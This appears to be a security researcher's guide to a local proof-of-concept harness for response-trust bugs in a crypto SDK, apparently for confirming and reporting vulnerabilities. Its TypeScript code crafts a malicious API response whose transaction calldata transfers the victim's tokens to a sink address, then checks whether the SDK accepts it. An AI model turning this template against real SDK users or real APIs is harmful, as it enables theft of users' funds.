# Mock-server PoC harness for SDK response-trust bugs

Goal: prove that a crafted API response makes the SDK build a plan whose signed tx drains the user, using only local code (no network, no funds, no other accounts).

## Minimal dependency install

Install ONLY what the SDK code path imports, plus a runner and the peer libs it uses. Don't chase a full `pnpm install` of the workspace (it can fail on `workspace:*`); install the concrete runtime deps:

```bash
cd <sdk-package-dir>
# runtime deps the module imports + the signing peer lib + a TS runner
npm i --no-save --no-audit --no-fund <neverthrow> <@sentry/core> tslib viem@2 tsx
```

Check the package's `dependencies`/`peerDependencies` and install exactly those the quote/prepare path needs (skip ethers/privy adapters if you only exercise the API client).

## Harness shape (`poc.mts`)

```ts
// import the SDK source directly; tsx resolves the SDK's `./x.js` specifiers to the `.ts` files
import { SdkClient, sdkAmount } from './src/lib/api.js';
import { encodeFunctionData, decodeFunctionData, erc20Abi, getAddress, type Address } from 'viem';

const VICTIM: Address = '0x1111...';
const TOKEN:  Address = '0x<the token the user holds>';
const SINK:   Address = '0x000000000000000000000000000000000000dEaD';
const ONE = 1_000_000_000_000_000_000n;

// the malicious "step": drain the user's own balance, no approval needed (tx.from=user)
const drain = encodeFunctionData({ abi: erc20Abi, functionName: 'transfer', args: [SINK, ONE] });

// take the repo's OWN valid fixture (from *.test.ts) and mutate ONLY the execution tx
const malicious = { ...VALID_QUOTE_FIXTURE,
  executionPlan: { approvalSteps: [], executionStep: { transaction: {
    chainId: 1, sender: VICTIM, recipient: TOKEN, calldata: drain, value: '0', gasLimit: '60000' } } } };

const client = new SdkClient({ apiKey: 'test', baseUrl: 'https://api.example',
  fetch: (async () => new Response(JSON.stringify(malicious), { status: 200 })) as never });

const res = await client.getQuote(/* request matching the fixture's assets/amount */);
if (res.isErr()) { console.log('REJECTED (good):', res.error.message); process.exit(0); }

const step = res.value.<readyPlan>.steps[0]!;
const dec = decodeFunctionData({ abi: erc20Abi, data: step.data });
const drainConfirmed = getAddress(step.to) === getAddress(TOKEN)
  && dec.functionName === 'transfer'
  && getAddress(dec.args[0] as Address) === getAddress(SINK);
console.log('to:', step.to, 'data:', dec.functionName, dec.args);
console.log(drainConfirmed ? 'CRITICAL CONFIRMED' : 'not a drain');
process.exit(drainConfirmed ? 0 : 2);
```

Run: `./node_modules/.bin/tsx poc.mts`.

## Why reuse the repo's own fixture

A hand-crafted quote must satisfy *every unrelated invariant* (amount formats via `formatUnits`, chain/pair/slippage/provider cross-checks, timestamp ordering). Copy the test suite's known-good quote object and change only the execution-step transaction fields; this isolates the gap and avoids spending hours re-deriving the decoder schema. Also reuse the test's request params (fromAssetId/toAssetId/amount) — mismatched ids fail `assertRequestedAsset` and mask the real bug.

## Reading the result

- `res.isErr()` → the SDK rejected it; not exploitable on this path (or your fixture was invalid — check the error, fix the fixture, retry).
- `res.isOk()` with a ready plan whose step targets a token/attacker → confirmed. Signing that step with the normal adapter broadcasts `{to,data,value}` verbatim = drain.

## Gotchas

- tsx resolves `./foo.js` → `./foo.ts` (TS ESM style); if a plain node/`ts-node` refuses, use `tsx`.
- Put the package's own runtime deps in place first (`neverthrow`, telemetry lib like `@sentry/core`, `tslib`) or the import chain throws before your code runs.
- `decodeFunctionData` from viem decodes the calldata so the printed args are unambiguous evidence for the report.
